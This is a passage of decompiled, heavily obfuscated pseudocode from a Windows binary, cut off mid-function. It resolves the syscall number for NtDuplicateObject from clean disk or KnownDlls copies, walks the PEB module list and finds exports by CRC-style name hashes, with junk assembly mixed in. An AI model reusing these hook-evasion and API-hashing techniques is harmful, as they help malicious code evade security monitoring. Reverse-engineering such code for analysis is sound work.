  *(_OWORD *)&v426[8] = 0i64;
  sub_7FF61F387EE0(v426);
  v49 = BYTE4(g_SSN_NtDuplicateObject);
  if ( BYTE4(g_SSN_NtDuplicateObject) == 1 )
  {
    v50 = g_SSN_NtDuplicateObject;
    v51 = 1233210801 * *(_DWORD *)off_7FF61FA4CEB0(0xC15CCBD017FC71CCui64, 0x6EB10D3A4C47D127i64, v444) % 0x1Fu;
    v52 = -20484810 << v51;
    v53 = 0xFF63B69B >> ~v51;
    v54 = (_DWORD *)off_7FF61FA4CE60(0x49F8943F9F264BA0i64, 0xFFD30B7614BEB4C9ui64, v444);
    v55 = v52 | v53;
    LOBYTE(_R8D) = (char)~v56 >> 7;
    LOBYTE(_R8D) = __ROR4__(_R8D, (unsigned __int64)(138547333 * v55) >> 32);
    _CL = 32 * ((unsigned int)v55 / 0x1F);
    __asm { rcr     r8b, cl }
    v59 = (unsigned int)v55 % 0x1F;
    v60 = ((unsigned int)(445198071 * *v54) >> (v59 + 1)) | ((445198071 * *v54) << (v59 ^ 0x1F));
    v61 = v60 % 0xA - 7;
    if ( v60 % 0xA < 7 )
      v61 = v60 % 0xA + 3;
    v62 = (*((__int64 (__fastcall **)(_QWORD, _QWORD, _BYTE *))&unk_7FF61FA4CAD8 + v61 + 101))(
            (v50 ^ ((0x17C345CDu >> v59) | (797346715 << (v59 ^ 0x1F))))
          - ((2111489498 << v59) | (0x3EED62EDu >> (v59 ^ 0x1F))),
            v60,
            v444);
    v63 = (_DWORD *)off_7FF61FA4CE78(0x73DF89CFEFD60DDCi64, 0xD9511D0AA379490Bui64, v444);
    _R8 = v64;
    __asm { rcl     r8b, 10h }
    _R8D = v62 >> (v60 % 0x1F + 1);
    LOBYTE(v67) = ~(v60 % 0x1F);
    v68 = _R8D | (v62 << v67);
    HIBYTE(v67) = ((unsigned __int16)(v60 % 0x1F) >> 8 << v67) + (v67 ^ 0x8C);
    LODWORD(v6) = v55 ^ (1861206045 * *v63);
    LOBYTE(_R8D) = _R8D - 57 - (__CFSHR__(v67 >> 7, -102) - 78);
    __asm { rcl     r8b, 13h }
    v69 = (unsigned int)v6 % 0xA - 7;
    if ( (unsigned int)v6 % 0xA < 7 )
      v69 = (unsigned int)v6 % 0xA + 3;
    v70 = v6 ^ (*((__int64 (__fastcall **)(_QWORD, _QWORD, _BYTE *))&unk_7FF61FA4CAD8 + v69 + 101))(
                 v68,
                 (unsigned int)v6,
                 v426);
    v3 = (1161068838 << v59) | (0x229A4093u >> (((unsigned int)v55 % 0x1F) ^ 0x1F));
    _BitScanReverse(&v71, (unsigned __int16)v395);
    LOBYTE(v71) = (v71 ^ 9) - v70;
    _ECX = 10 * ((unsigned int)v3 / 0xA);
    _R9 = v71 & 0xFFFB & ~(1 << (v6 & 0xF));
    __asm { rcl     r9b, cl }
    v74 = (unsigned int)v3 % 0xA - 7;
    if ( (unsigned int)v3 % 0xA < 7 )
      v74 = (unsigned int)v3 % 0xA + 3;
    v75 = (*((__int64 (__fastcall **)(_QWORD, _QWORD, _BYTE *))&unk_7FF61FA4CAD8 + v74 + 101))(
            v70,
            (unsigned int)v3,
            v444);
    v76 = v75 - v3;
    if ( v75 == (_DWORD)v3 )
      goto LABEL_69;
LABEL_74:
    if ( (v49 & 1) == 0 )
    {
      v83 = 1233210801 * *(_DWORD *)off_7FF61FA4CEB0(0xC15CCBD017FC71CCui64, 0x6EB10D3A4C47D127i64, v444);
      _BitScanForward(&_DI, (unsigned __int16)v395);
      _ECX = v83 / 0x1F;
      __asm { rcr     dil, cl }
      _R8 = v6;
      LOBYTE(_ECX) = v83 % 0x1F;
      __asm { rcl     r8w, cl }
      v89 = (-20484810 << _ECX) | (0xFF63B69B >> ~(_BYTE)_ECX);
      v90 = v89 % 0x1F;
      v91 = (v89 % 0x1F) ^ 0x1F;
      _R9 = (v84 >> 1) & 0x72BB | (1 << ((-31 * (v89 / 0x1F)) & 0xF));
      v93 = (1161068838 << (v89 % 0x1F)) | (0x229A4093u >> ((v89 % 0x1F) ^ 0x1F));
      _RCX = (unsigned int)v93 + v76;
      __asm { rcl     r9b, cl }
      v95 = ((1161068838 << (v89 % 0x1F)) | (0x229A4093u >> ((v89 % 0x1F) ^ 0x1F))) % 0xA;
      v96 = 101i64;
      if ( v95 != 9 )
        v96 = v95 + 102;
      v97 = qword_7FF61FA4C638[v96](_RCX, v93, v426);
      v98 = (_DWORD *)off_7FF61FA4CE78(0x73DF89CFEFD60DDCi64, 0xD9511D0AA379490Bui64, v444);
      v99 = v89 ^ (1861206045 * *v98);
      v100 = v99 ^ v97;
      v101 = (v89 ^ (1861206045 * *v98)) % 0xA;
      v102 = 101i64;
      if ( v101 != 9 )
        v102 = v101 + 102;
      v103 = qword_7FF61FA4C638[v102](v100, v99, v444);
      _RAX = (_DWORD *)off_7FF61FA4CE60(0x49F8943F9F264BA0i64, 0xFFD30B7614BEB4C9ui64, v444);
      _BitScanReverse(&_R8D, v76);
      v106 = ((unsigned int)(445198071 * *_RAX) >> (v89 % 0x1F + 1)) | ((445198071 * *_RAX) << v91);
      _CL = -123 * (((unsigned int)(445198071 * *_RAX) >> (v89 % 0x1F + 1)) | ((-9 * *(_BYTE *)_RAX) << v91));
      __asm { rcr     r8w, cl }
      BYTE1(_R8D) = (unsigned __int16)((unsigned __int64)(138547333 * v106) >> 32) >> 8;
      LOBYTE(_R8D) = ((unsigned __int64)(138547333 * v106) >> 32) | 0xC;
      LOWORD(_R8D) = _byteswap_ushort((__int16)_R8D >> 15);
      LODWORD(_RAX) = (unsigned int)v106 % 0x1F;
      _CL = (unsigned int)v106 % 0x1F + 1;
      __asm { rcr     r8w, cl }
      v109 = v103 << _CL;
      LOBYTE(_RAX) = ~((unsigned int)v106 % 0x1F);
      v110 = (char)_RAX;
      LOWORD(_RAX) = __ROR2__((_WORD)_RAX, (char)_RAX);
      LOBYTE(_RAX) = (unsigned __int8)_RAX >> v110;
      v111 = v103 >> v110;
      _CL = __ROL1__(v110, v110);
      __asm { rcr     eax, cl }
      v3 = v109 | v111;
      v113 = 101i64;
      if ( (unsigned int)v106 % 0xA != 9 )
        v113 = (unsigned int)v106 % 0xA + 102;
      v114 = qword_7FF61FA4C638[v113]((unsigned int)v3, v106, v444);
      _CL = v89 % 0x1F;
      LOBYTE(_R9) = __ROL1__(v116, 180);
      _R10 <<= 13;
      LOBYTE(_R10) = (_BYTE)_R10 << v90;
      __asm { rcr     r9, cl }
      _CX = (v89 % 0x1F) ^ 0x1F;
      __asm
      {
        rcr     r10w, cl
        rcl     ch, 3Fh
        rcr     ch, 30h
      }
      g_SSN_NtDuplicateObject = (((2111489498 << v90) | (0x3EED62EDu >> v91)) + v114) ^ ((0x17C345CDu >> v90) | (797346715 << v91)) | 0x100000000i64;
    }
LABEL_273:
    v77 = 0i64;
    goto LABEL_274;
  }
  v76 = Exens_ResolveSSN_FromCleanDiskOrKnownDlls(793603210, -619745537);
  if ( v76 )
    goto LABEL_74;
LABEL_69:
  if ( qword_7FF61FA5C690 )
  {
    v77 = qword_7FF61FA5C690 ^ 0x57B13D1AE8C91977i64;
    v76 = 0;
    goto LABEL_274;
  }
  Ldr = NtCurrentPeb()->Ldr;
  p_InMemoryOrderModuleList = (__int64)&Ldr->InMemoryOrderModuleList;
  _RDI = (__int64)Ldr->InMemoryOrderModuleList.Flink;
  sub_7FF61F871010(v459, _RDI - 16, 152i64);
  Ldr = (PPEB_LDR_DATA)((char *)Ldr + 16);
  sub_7FF61F871010(&v465, Ldr, 152i64);
  *(_QWORD *)&v444[8] = _RDI;
  sub_7FF61F871010(&v444[16], v459, 152i64);
  v446 = 1;
  v447 = p_InMemoryOrderModuleList;
  sub_7FF61F871010(v448, &v465, 152i64);
  v449 = 1;
  v450[0] = 0;
  sub_7FF6202520E9(0i64, v450, 0i64);
  sub_7FF61F871010(v426, v444, 352i64);
  v442 = v450[0];
  v406 = *(_QWORD *)v426;
  v475 = *(_QWORD *)&v426[16];
  v129 = *(_QWORD *)&v426[8];
  LOWORD(v3) = (char)(((unsigned __int8)v459 | (1 << (v128 & 0xF))) - 1);
  v476 = *(_QWORD *)&v426[24];
  v501 = *(_QWORD *)&v426[32];
  *(_OWORD *)v444 = v427;
  *(_OWORD *)&v444[16] = v428;
  v131 = ((_BYTE)_RDI << v130) - (__CFSHR__(v3, v130) + 55);
  *(_OWORD *)&v444[32] = v429;
  _EAX = v132;
  v445 = v430;
  __asm { rcr     eax, 0Dh }
  LOBYTE(_RDI) = (_BYTE)Ldr;
  v134 = v431;
  LOWORD(_RDI) = ~(unsigned __int16)(_RDI >> v131);
  v506 = v432;
  v507 = v433;
  v503 = v434;
  _CL = (_BYTE)v127 + v131;
  __asm { rcl     di, cl }
  v137 = v136;
  *(_OWORD *)&v459[32] = v437;
  *(_OWORD *)&v459[16] = v436;
  *(_OWORD *)v459 = v435;
  LOBYTE(v137) = __ROL1__(v136, _CL);
  v138 = v438;
  _RSI = v137 << _CL;
  *(_DWORD *)((char *)v508 + 3) = *(_DWORD *)((char *)v439 + 3);
  v508[0] = v439[0];
  v3 = v440;
  v140 = v441;
  __asm { rcl     esi, 3Dh }
  v511 = v441;
LABEL_87:
  v510 = v140 & (v129 != v3);
  v451 = v134;
  v502 = v134 >> 1;
  v458 = v134 & 0xFFFE;
  while ( 1 )
  {
    LOBYTE(v509) = v138;
    if ( (v138 & 1) != 0 )
    {
      if ( v129 == v3 )
        goto LABEL_214;
      v425 = 0;
      v467 = 0;
      if ( v134 < 2u )
      {
        v141 = 7i64;
        v142 = 0i64;
        v143 = 0i64;
        v144 = 0i64;
        goto LABEL_98;
      }
      v477 = 0i64;
      *(_QWORD *)&v478 = 0i64;
      *((_QWORD *)&v478 + 1) = 7i64;
      v149 = &v477;
      if ( v134 <= 0xFu )
      {
        v199 = v502;
        *(_QWORD *)&v478 = v502;
        sub_7FF61F8716B0(&v477, 0i64);
        *((_WORD *)&v477 + v199) = 0;
        if ( *((_QWORD *)&v478 + 1) < 8ui64 )
          goto LABEL_97;
      }
      else
      {
        sub_7FF61F220190((unsigned int)&v477, v502, (_DWORD)v127, v502, 0);
        if ( *((_QWORD *)&v478 + 1) < 8ui64 )
        {
LABEL_97:
          sub_7FF61F871010(v149, v503, v451);
          v143 = *((_QWORD *)&v477 + 1);
          v144 = (void *)v477;
          v141 = *((_QWORD *)&v478 + 1);
          v142 = v478;
LABEL_98:
          v480 = v144;
          v481 = v143;
          v482 = v142;
          v483 = v141;
          v484 = 1;
          sub_7FF61F24DE70(&v465, &v480);
          if ( v484 == 1 && v483 >= 8 )
          {
            v150 = v480;
            if ( 2 * v483 + 2 >= 0x1000 )
            {
              if ( (unsigned __int64)v480 - *((_QWORD *)v480 - 1) - 8 >= 0x20 )
                sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
              v150 = (void *)*((_QWORD *)v480 - 1);
            }
            sub_7FF61F55F4AC(v150);
          }
          v147 = *((_QWORD *)&v465 + 1);
          v148 = v465;
          v145 = *((_QWORD *)&v466 + 1);
          v146 = v466;
          goto LABEL_105;
        }
      }
      v149 = (__int128 *)v477;
      goto LABEL_97;
    }
    if ( !v510 )
    {
LABEL_214:
      v208 = 1;
      goto LABEL_216;
    }
    v425 = 0;
    v145 = 7i64;
    v146 = 0i64;
    v147 = 0i64;
    v148 = 0i64;
LABEL_105:
    v468 = v148;
    v469 = v147;
    v470 = v146;
    v471 = v145;
    v472 = 1;
    sub_7FF61F24DE70(&v423, &v468);
    if ( v472 == 1 && v471 >= 8 )
    {
      v151 = v468;
      if ( 2 * v471 + 2 >= 0x1000 )
      {
        if ( (unsigned __int64)(v468 - 8 - *(_QWORD *)(v468 - 8)) >= 0x20 )
          sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
        v151 = *(_QWORD *)(v468 - 8);
      }
      sub_7FF61F55F4AC(v151);
    }
    v464 = v424;
    v463 = v423;
    v152 = &v463;
    if ( *((_QWORD *)&v424 + 1) >= 8ui64 )
      v152 = (__int128 *)v463;
    if ( (_QWORD)v424 )
    {
      v153 = (__int128 *)((char *)v152 + 2 * v424);
      v154 = v152;
      do
      {
        *(_WORD *)v154 = sub_7FF61F842EE4(*(unsigned __int16 *)v152);
        v152 = (__int128 *)((char *)v152 + 2);
        v154 = (__int128 *)((char *)v154 + 2);
      }
      while ( v152 != v153 );
      v140 = v511;
      if ( (_QWORD)v464 )
      {
        v155 = *((_QWORD *)&v464 + 1);
        v156 = &v463;
        if ( *((_QWORD *)&v464 + 1) >= 8ui64 )
          v156 = (__int128 *)v463;
        LODWORD(v127) = -1;
        v157 = 0i64;
        do
        {
          v158 = *((unsigned __int16 *)v156 + v157);
          _R8D = dword_7FF61F992E40[(unsigned __int8)(v158 ^ (unsigned __int8)v127)] ^ ((unsigned int)v127 >> 8) ^ 0xFEA1C0DE;
          v160 = dword_7FF61F992E40[(v158 >> 8) ^ (unsigned __int8)_R8D] ^ (_R8D >> 8);
          LOBYTE(_R8D) = 12;
          __asm { rcr     r8b, 0B4h }
          LODWORD(v127) = v160 ^ 0xFEA1C0DE;
          ++v157;
        }
        while ( (_QWORD)v464 != v157 );
        if ( v160 == 656884054 )
        {
          v422 = v445;
          LOWORD(v155) = WORD4(v464);
          v421 = *(_OWORD *)&v444[32];
          v420 = *(_OWORD *)&v444[16];
          v419 = *(_OWORD *)v444;
          v473 = v506;
          v474 = v507;
          v414 = *(_OWORD *)v459;
          v415 = *(_OWORD *)&v459[16];
          v416 = *(_OWORD *)&v459[32];
          *(_DWORD *)((char *)v505 + 3) = *(_DWORD *)((char *)v508 + 3);
          v505[0] = v508[0];
          v161 = 1;
          v453 = v501;
          v454 = v476;
          v456 = v475;
          v457 = v129;
          v455 = v134;
          v452 = v503;
          goto LABEL_189;
        }
      }
    }
    v479 = 0;
    v425 = 0;
    if ( (v509 & 1) == 0 )
    {
      v167 = 7i64;
      v168 = 0i64;
      v169 = 0i64;
      v170 = 0i64;
      goto LABEL_138;
    }
    v467 = 0;
    v162 = &v460;
    if ( v134 < 2u )
    {
      v163 = 7i64;
      v164 = 0i64;
      v165 = 0i64;
      v166 = 0i64;
      goto LABEL_131;
    }
    v460 = 0i64;
    v461 = 0i64;
    v462 = 7i64;
    if ( v134 <= 0xFu )
    {
      v200 = v502;
      v461 = v502;
      sub_7FF61F8716B0(&v460, 0i64);
      *((_WORD *)&v460 + v200) = 0;
      if ( v462 < 8 )
        goto LABEL_130;
LABEL_129:
      v162 = (__int128 *)v460;
      goto LABEL_130;
    }
    sub_7FF61F220190((unsigned int)&v460, v502, (_DWORD)v127, v502, 0);
    if ( v462 >= 8 )
      goto LABEL_129;
LABEL_130:
    sub_7FF61F871010(v162, v503, v451);
    v165 = *((_QWORD *)&v460 + 1);
    v166 = (void *)v460;
    v164 = v461;
    v163 = v462;
LABEL_131:
    v480 = v166;
    v481 = v165;
    v482 = v164;
    v483 = v163;
    v484 = 1;
    sub_7FF61F24DE70(&v465, &v480);
    if ( v484 == 1 && v483 >= 8 )
    {
      v171 = v480;
      if ( 2 * v483 + 2 >= 0x1000 )
      {
        if ( (unsigned __int64)v480 - *((_QWORD *)v480 - 1) - 8 >= 0x20 )
          sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
        v171 = (void *)*((_QWORD *)v480 - 1);
      }
      sub_7FF61F55F4AC(v171);
    }
    v169 = *((_QWORD *)&v465 + 1);
    v170 = v465;
    v167 = *((_QWORD *)&v466 + 1);
    v168 = v466;
LABEL_138:
    v468 = v170;
    v469 = v169;
    v470 = v168;
    v471 = v167;
    v472 = 1;
    sub_7FF61F24DE70(&v423, &v468);
    if ( v472 == 1 && v471 >= 8 )
    {
      v174 = v468;
      if ( 2 * v471 + 2 >= 0x1000 )
      {
        if ( (unsigned __int64)(v468 - 8 - *(_QWORD *)(v468 - 8)) >= 0x20 )
          goto LABEL_469;
        v174 = *(_QWORD *)(v468 - 8);
      }
      sub_7FF61F55F4AC(v174);
    }
    v466 = v424;
    _BitScanReverse(&_AX, v173);
    v465 = v423;
    __asm { rcl     ah, 25h }
    if ( !(_QWORD)v424 )
      goto LABEL_148;
    v176 = &v465;
    if ( *((_QWORD *)&v466 + 1) >= 8ui64 )
      v176 = (__int128 *)v465;
    v177 = (char *)v176 + 2 * v424;
    LOWORD(v172) = 46;
    v178 = sub_7FF61F579240(v176, v177, v172);
    v179 = v178 != (_QWORD)v177;
    v180 = v178 - (_QWORD)v176;
    if ( v180 != -2 && v179 )
    {
      v392 = &v480;
      _CX = _byteswap_ushort((unsigned __int16)v395 + 1848);
      __asm { rcl     ch, 9Ah }
      sub_7FF61F24E070(&v417, &v465, 0i64, v180 >> 1);
      if ( *((_QWORD *)&v466 + 1) >= 8ui64 )
      {
        v197 = v465;
        if ( (unsigned __int64)(2i64 * *((_QWORD *)&v466 + 1) + 2) >= 0x1000 )
        {
          if ( (unsigned __int64)(v465 - 8 - *(_QWORD *)(v465 - 8)) >= 0x20 )
            sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
          v197 = *(_QWORD *)(v465 - 8);
        }
        sub_7FF61F55F4AC(v197);
      }
    }
    else
    {
LABEL_148:
      v418 = v466;
      v417 = v465;
    }
    v407 = v417;
    v408 = v418;
    *(_QWORD *)&v418 = 0i64;
    *((_QWORD *)&v418 + 1) = 7i64;
    LOWORD(v417) = 0;
    v409 = 1;
    sub_7FF61F24DE70(&v477, &v407);
    if ( v409 == 1 )
    {
      if ( *((_QWORD *)&v408 + 1) >= 8ui64 )
      {
        v182 = v407;
        if ( (unsigned __int64)(2i64 * *((_QWORD *)&v408 + 1) + 2) >= 0x1000 )
        {
          if ( (unsigned __int64)(v407 - 8 - *(_QWORD *)(v407 - 8)) >= 0x20 )
            sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
          v182 = *(_QWORD *)(v407 - 8);
        }
        sub_7FF61F55F4AC(v182);
      }
      *(_QWORD *)&v408 = 0i64;
      *((_QWORD *)&v408 + 1) = 7i64;
      LOWORD(v407) = 0;
    }
    if ( *((_QWORD *)&v418 + 1) >= 8ui64 )
    {
      v183 = v417;
      if ( (unsigned __int64)(2i64 * *((_QWORD *)&v418 + 1) + 2) >= 0x1000 )
      {
        if ( (unsigned __int64)(v417 - 8 - *(_QWORD *)(v417 - 8)) >= 0x20 )
          sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
        v183 = *(_QWORD *)(v417 - 8);
      }
      sub_7FF61F55F4AC(v183);
    }
    v466 = v478;
    v465 = v477;
    _CX = __ROL8__(v181, 169) & 0xFEFF;
    v185 = *((_QWORD *)&v478 + 1);
    __asm { rcl     cx, cl }
    v187 = v477;
    v188 = &v465;
    if ( *((_QWORD *)&v478 + 1) >= 8ui64 )
      v188 = (__int128 *)v465;
    if ( !(_QWORD)v478 )
    {
      v161 = 0;
      v140 = v511;
      if ( *((_QWORD *)&v478 + 1) > 7ui64 )
        goto LABEL_184;
      goto LABEL_188;
    }
    v189 = 2 * v478;
    v190 = 0i64;
    do
    {
      *(_WORD *)((char *)v188 + v190) = sub_7FF61F842EE4(*(unsigned __int16 *)((char *)v188 + v190));
      v190 += 2i64;
    }
    while ( v189 != v190 );
    v187 = v465;
    v185 = *((_QWORD *)&v466 + 1);
    v140 = v511;
    if ( !(_QWORD)v466 )
    {
      v161 = 0;
LABEL_181:
      if ( *((_QWORD *)&v466 + 1) > 7ui64 )
        goto LABEL_184;
      goto LABEL_188;
    }
    v127 = &v465;
    if ( *((_QWORD *)&v466 + 1) >= 8ui64 )
      v127 = (__int128 *)v465;
    v191 = -1;
    v192 = 0i64;
    do
    {
      v193 = *((unsigned __int16 *)v127 + v192);
      v194 = dword_7FF61F992E40[(unsigned __int8)(v193 ^ v191)] ^ (v191 >> 8) ^ 0xFEA1C0DE;
      v195 = dword_7FF61F992E40[(v193 >> 8) ^ (unsigned __int8)v194] ^ (v194 >> 8);
      v191 = v195 ^ 0xFEA1C0DE;
      ++v192;
    }
    while ( (_QWORD)v466 != v192 );
    if ( v195 == 656884054 )
    {
      v422 = v445;
      v421 = *(_OWORD *)&v444[32];
      v420 = *(_OWORD *)&v444[16];
      v419 = *(_OWORD *)v444;
      v473 = v506;
      v474 = v507;
      v414 = *(_OWORD *)v459;
      v415 = *(_OWORD *)&v459[16];
      v416 = *(_OWORD *)&v459[32];
      LODWORD(v127) = *(_DWORD *)((char *)v508 + 3);
      *(_DWORD *)((char *)v505 + 3) = *(_DWORD *)((char *)v508 + 3);
      v505[0] = v508[0];
      v161 = 1;
      v452 = v503;
      v455 = v134;
      v457 = v129;
      v456 = v475;
      v454 = v476;
      v453 = v501;
      goto LABEL_181;
    }
    v161 = 0;
    if ( *((_QWORD *)&v466 + 1) >= 8ui64 )
    {
LABEL_184:
      if ( (unsigned __int64)(2 * v185 + 2) >= 0x1000 )
      {
        if ( (unsigned __int64)(v187 - 8 - *(_QWORD *)(v187 - 8)) >= 0x20 )
          sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
        v187 = *(_QWORD *)(v187 - 8);
      }
      sub_7FF61F55F4AC(v187);
    }
LABEL_188:
    v155 = *((_QWORD *)&v464 + 1);
LABEL_189:
    v138 = v509;
    if ( v155 >= 8 )
    {
      v198 = v463;
      if ( 2 * v155 + 2 >= 0x1000 )
      {
        if ( (unsigned __int64)(v463 - 8 - *(_QWORD *)(v463 - 8)) >= 0x20 )
          sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
        v198 = *(_QWORD *)(v463 - 8);
      }
      sub_7FF61F55F4AC(v198);
    }
    if ( v161 )
      break;
    if ( (v138 & 1) != 0 )
    {
      v129 = v501;
      v475 = *(_QWORD *)(v501 - 16);
      v476 = *(_QWORD *)(v501 - 8);
      v201 = *(_QWORD *)v501;
      v445 = *(_OWORD *)(v501 + 56);
      *(_OWORD *)&v444[32] = *(_OWORD *)(v501 + 40);
      *(_OWORD *)&v444[16] = *(_OWORD *)(v501 + 24);
      *(_OWORD *)v444 = *(_OWORD *)(v501 + 8);
      v134 = *(_WORD *)(v501 + 72);
      v507 = *(_WORD *)(v501 + 78);
      v506 = *(_DWORD *)(v501 + 74);
      v503 = *(_QWORD *)(v501 + 80);
      *(_OWORD *)&v459[16] = *(_OWORD *)(v501 + 104);
      *(_OWORD *)&v459[32] = *(_OWORD *)(v501 + 120);
      *(_OWORD *)v459 = *(_OWORD *)(v501 + 88);
      v501 = v201;
      goto LABEL_87;
    }
  }
  v208 = 0;
LABEL_216:
  if ( v442 )
    ((void (__fastcall *)(_QWORD))loc_7FF62034F7BD)(0i64);
  if ( v208 )
  {
    v209 = sub_7FF61F55F470(32i64);
    *(_BYTE *)(v209 + 8) = 32;
    *(_DWORD *)(v209 + 16) = 1780122670;
    *(_WORD *)(v209 + 20) = 280;
    *(_QWORD *)v209 = &unk_7FF61F98AEE0;
    v459[8] = 32;
    *(_QWORD *)v459 = &unk_7FF61F98AEF0;
    v459[16] = 0;
    *(_QWORD *)&v459[24] = v209;
    sub_7FF61F24DD60(v426, v459);
    v210 = *(_QWORD *)&v426[24];
    v211 = *(_QWORD *)&v426[32];
    _R15 = *(_QWORD *)&v426[8];
    v213 = *(_QWORD *)&v426[16];
    memset(&v426[8], 0, 32);
    *(_QWORD *)v444 = &unk_7FF61F98AF00;
    memset(&v444[8], 0, 32);
    sub_7FF61F289F10(v444);
    sub_7FF61F21FAE0(v426);
    *(_QWORD *)v459 = &unk_7FF61F98AEF0;
    if ( *(_QWORD *)&v459[24] )
      (***(void (__fastcall ****)(_QWORD, __int64))&v459[24])(*(_QWORD *)&v459[24], 1i64);
    v499 = 0;
    *(_QWORD *)&v485[8] = _R15;
    *(_QWORD *)&v485[16] = v213;
    *(_QWORD *)&v485[24] = v210;
    *(_QWORD *)v485 = &unk_7FF61F98AF00;
    *(_QWORD *)&v485[32] = v211;
    v214 = sub_7FF61F55F470(24i64);
    *(_BYTE *)(v214 + 8) = 1;
    *(_DWORD *)(v214 + 16) = 1273154644;
    *(_WORD *)(v214 + 20) = 21;
    *(_QWORD *)v214 = &unk_7FF61F98AA70;
    *(_QWORD *)v444 = v214;
    sub_7FF61F28A0E0(&v485[8], v444);
    if ( *(_QWORD *)v444 )
      (***(void (__fastcall ****)(_QWORD, __int64))v444)(*(_QWORD *)v444, 1i64);
    v215 = *(_QWORD *)&v485[24];
    v216 = *(_QWORD **)&v485[8];
    v217 = *(_QWORD **)&v485[16];
    memset(&v485[8], 0, 32);
    *(_QWORD *)v444 = &unk_7FF61F98AF00;
    memset(&v444[8], 0, 32);
    sub_7FF61F289F10(v444);
    if ( (v499 & 1) == 0 )
    {
      __asm { rcl     r15b, cl }
      *(_QWORD *)v485 = &unk_7FF61F98AA68;
      v220 = *(_QWORD **)&v485[8];
      if ( *(_QWORD *)&v485[8] )
      {
        v221 = *(_QWORD **)&v485[16];
        if ( *(_QWORD *)&v485[8] != *(_QWORD *)&v485[16] )
        {
          do
          {
            if ( *v220 )
              (**(void (__fastcall ***)(_QWORD, __int64))*v220)(*v220, 1i64);
            ++v220;
          }
          while ( v220 != v221 );
          v220 = *(_QWORD **)&v485[8];
        }
        if ( *(_QWORD *)&v485[24] - (_QWORD)v220 >= 0x1000ui64 )
        {
          if ( (unsigned __int64)v220 - *(v220 - 1) - 8 >= 0x20 )
            sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
          v220 = (_QWORD *)*(v220 - 1);
        }
        sub_7FF61F55F4AC(v220);
      }
    }
    goto LABEL_262;
  }
  v499 = 1;
  *(_QWORD *)v485 = v406;
  *(_QWORD *)&v485[8] = v457;
  *(_QWORD *)&v485[16] = v456;
  *(_QWORD *)&v485[24] = v454;
  *(_QWORD *)&v485[32] = v453;
  v486 = v419;
  v487 = v420;
  v488 = v421;
  v489 = v422;
  v490 = v455;
  v491 = v473;
  v492 = v474;
  v493 = v452;
  v494 = v414;
  v495 = v415;
  v496 = v416;
  v497 = v509;
  *(_DWORD *)v498 = v505[0];
  *(_DWORD *)&v498[3] = *(_DWORD *)((char *)v505 + 3);
  sub_7FF61F871010(v394, v485, 176i64);
  if ( v397 != 1
    || (v222 = v396) == 0
    || *(_WORD *)v396 != 23117
    || (v223 = *(int *)(v396 + 60), *(_DWORD *)(v396 + v223) != 17744)
    || (v224 = v396 + v223, v225 = *(unsigned __int16 *)(v224 + 24), v225 != 267) && v225 != 523 )
  {
    v231 = sub_7FF61F55F470(24i64);
    *(_BYTE *)(v231 + 8) = 1;
    *(_DWORD *)(v231 + 16) = 1780122670;
    *(_WORD *)(v231 + 20) = 49;
    *(_QWORD *)v231 = &unk_7FF61F98AA70;
    BYTE8(v465) = 32;
    *(_QWORD *)&v465 = &unk_7FF61F98AEF0;
    LOBYTE(v466) = 1;
    *((_QWORD *)&v466 + 1) = v231;
    sub_7FF61F24DD60(v459, &v465);
    goto LABEL_240;
  }
  _DI = v129;
  v227 = 16 * (unsigned int)((unsigned __int16)v225 != 267);
  __asm { rcl     dil, 89h }
  v228 = *(unsigned int *)(v227 + v224 + 120);
  if ( !*(_DWORD *)(v227 + v224 + 120) || (v229 = *(unsigned int *)(v396 + v228 + 24), !*(_DWORD *)(v396 + v228 + 24)) )
  {
LABEL_451:
    v385 = sub_7FF61F55F470(32i64);
    *(_BYTE *)(v385 + 8) = 32;
    *(_DWORD *)(v385 + 16) = 1780122670;
    *(_WORD *)(v385 + 20) = 66;
    *(_QWORD *)v385 = &unk_7FF61F98AEE0;
    BYTE8(v465) = 32;
    *(_QWORD *)&v465 = &unk_7FF61F98AEF0;
    LOBYTE(v466) = 0;
    *((_QWORD *)&v466 + 1) = v385;
    sub_7FF61F24DD60(v459, &v465);
LABEL_240:
    v232 = *(_OWORD *)&v459[8];
    v233 = *(_OWORD *)&v459[24];
    memset(&v459[8], 0, 32);
    *(_QWORD *)v485 = &unk_7FF61F98AF00;
    memset(&v485[8], 0, 32);
    *(_OWORD *)&v426[8] = v232;
    *(_OWORD *)&v426[24] = v233;
    *(_QWORD *)v426 = &unk_7FF61F98AF00;
    LOBYTE(v427) = 0;
    sub_7FF61F289F10(v485);
    sub_7FF61F21FAE0(v459);
    *(_QWORD *)&v465 = &unk_7FF61F98AEF0;
    if ( *((_QWORD *)&v466 + 1) )
      (***((void (__fastcall ****)(_QWORD, __int64))&v466 + 1))(*((_QWORD *)&v466 + 1), 1i64);
    goto LABEL_242;
  }
  v509 = v227 + v224 + 120;
  v230 = *(unsigned int *)(v396 + v228 + 32) + v396;
  v3 = 0i64;
  while ( 1 )
  {
    if ( *(_DWORD *)(v230 + 4 * v3) )
    {
      v377 = (unsigned __int8 *)(v222 + *(unsigned int *)(v230 + 4 * v3));
      v378 = sub_7FF61F871C40(v377);
      if ( v378 )
      {
        _ECX = -1;
        if ( v378 != 1 )
        {
          v379 = v378 & 0xFFFFFFFFFFFFFFFEui64;
          do
          {
            _R9 = (char)v377;
            __asm { rcr     r9b, cl }
            v384 = dword_7FF61F992E40[*v377 ^ (unsigned __int8)_ECX] ^ (_ECX >> 8) ^ 0xFEA1C0DE;
            v380 = dword_7FF61F992E40[v377[1] ^ (unsigned __int8)v384] ^ (v384 >> 8);
            _ECX = v380 ^ 0xFEA1C0DE;
            v377 += 2;
            v379 -= 2i64;
          }
          while ( v379 );
        }
        if ( (v378 & 1) != 0 )
        {
          v379 = *v377 ^ (unsigned int)(unsigned __int8)_ECX;
          v380 = dword_7FF61F992E40[v379] ^ (_ECX >> 8);
        }
        if ( v380 == -748338397 )
          break;
      }
    }
    if ( ++v3 == v229 )
      goto LABEL_451;
  }
  if ( (unsigned int)v229 <= (unsigned int)v3 )
  {
